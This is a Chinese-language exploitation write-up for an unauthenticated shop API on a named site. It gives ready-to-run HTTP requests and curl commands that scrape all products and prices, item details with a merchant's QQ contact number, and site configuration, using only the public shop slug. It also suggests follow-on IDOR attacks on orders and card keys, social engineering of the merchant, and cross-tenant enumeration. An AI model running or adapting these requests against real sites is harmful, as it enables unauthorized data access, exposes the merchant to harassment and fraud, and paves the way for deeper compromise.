# shopApi 店铺后端未授权（全免登录）

## 定性
"身份"= 请求体 `token` 字段 = URL 中已公开的店铺 slug（`/shop/NYnb` 的 `NYnb`）。
服务端不校验登录态、不校验 Cookie/会话，响应中也不回任何需要登录的字段。
→ 零凭据可批量拉全量商品与定价、按任意 goods_key 读详请与商户联系方式、读整站配置。

## 前置
- 已知公开店铺 slug（打开任意商品页，取 `/shop/<slug>` 路径段即可）
- 无需账号 / Cookie / CSRF / 特殊 UA
- 接口一律 `Content-Type: application/json`，`goodsList`、`goodsInfo` 均为 POST

## 1. 分页拉全量商品与定价（核心）
```
POST /shopApi/Shop/goodsList HTTP/1.1
Host: shop.luofk.com
Content-Type: application/json
Origin: https://shop.luofk.com
Referer: https://shop.luofk.com/shop/NYnb

{"token":"NYnb","keywords":"","category_id":0,"goods_type":"card","current":1,"pageSize":50}
```
判据：HTTP 200、`Content-Type: application/json`、`code=1`，`data` 为商品数组，字段含
`goods_key` / `price` / `real_price` / `status`（实测 17132 B）。
翻页：`current` 递增，或直接调大 `pageSize`。

curl 等价：
```bash
curl -sS --noproxy '*' -i 'https://shop.luofk.com/shopApi/Shop/goodsList' \
  -H 'Content-Type: application/json' \
  -H 'Origin: https://shop.luofk.com' \
  -H 'Referer: https://shop.luofk.com/shop/NYnb' \
  --data '{"token":"NYnb","keywords":"","category_id":0,"goods_type":"card","current":1,"pageSize":50}'
```

## 2. 任意 goods_key 直读详情 + 商户联系方式
```
POST /shopApi/Shop/goodsInfo HTTP/1.1
Host: shop.luofk.com
Content-Type: application/json
Origin: https://shop.luofk.com
Referer: https://shop.luofk.com/shop/NYnb

{"token":"NYnb","goods_key":"goods_a0e62426db562c0053ce85a2"}
```
判据：HTTP 200（实测 2609 B），`data.user.token=NYnb`、`data.contact_qq=3317992908`，
另有商品描述/库存/限购等字段。

## 3. 站点配置同样免鉴权（裸 curl 即可，无 UA 无 Cookie 无 Origin）
```
GET /shopApi/system/config?token=NYnb HTTP/1.1
Host: shop.luofk.com
```
判据：HTTP 200（实测 2843 B），返回站点标题/备案号/导航/客服配置。

## 阴性对照（怎么确认不是"匿名也行的公开页"）
- 去掉 `token` 或填错 token → `code` 非 1 / 空数组，说明 slug 是唯一身份而非无脑全开。
- 任何一条响应里都找不到 session/user-id 类字段 → 不是"登录后才返回"的数据。

## 常见失败原因
| 现象 | 原因 |
|---|---|
| 405 | 打了 GET；`goodsList`/`goodsInfo` 只收 POST |
| 400 / JSON 解析错 | 缺 `Content-Type: application/json`，或 body 非法 |
| `code!=1` / 空数组 | token 填了店铺名或数字 id；应填 `/shop/<slug>` 的 slug |
| 空数组但 token 正确 | `goods_type`/`category_id` 不对（本店 `card`），先不带过滤条件试 |
| 404 | 接口前缀随部署不同，先从首页 bundle 里 grep `shopApi` 确认真实前缀 |

## 后续可接的利用面（未在本条目内验证，打同族站时按需探）
- 用爬到的 `goods_key` 走下单/查单接口，看订单号、卡密是否也同源免鉴权（IDOR 常规下一步）。
- 商品详情里的 `contact_qq`/企微 → 商户侧社工与同族站点关联。
- 多店铺同后端时，换 token 即换租户，可做跨店枚举。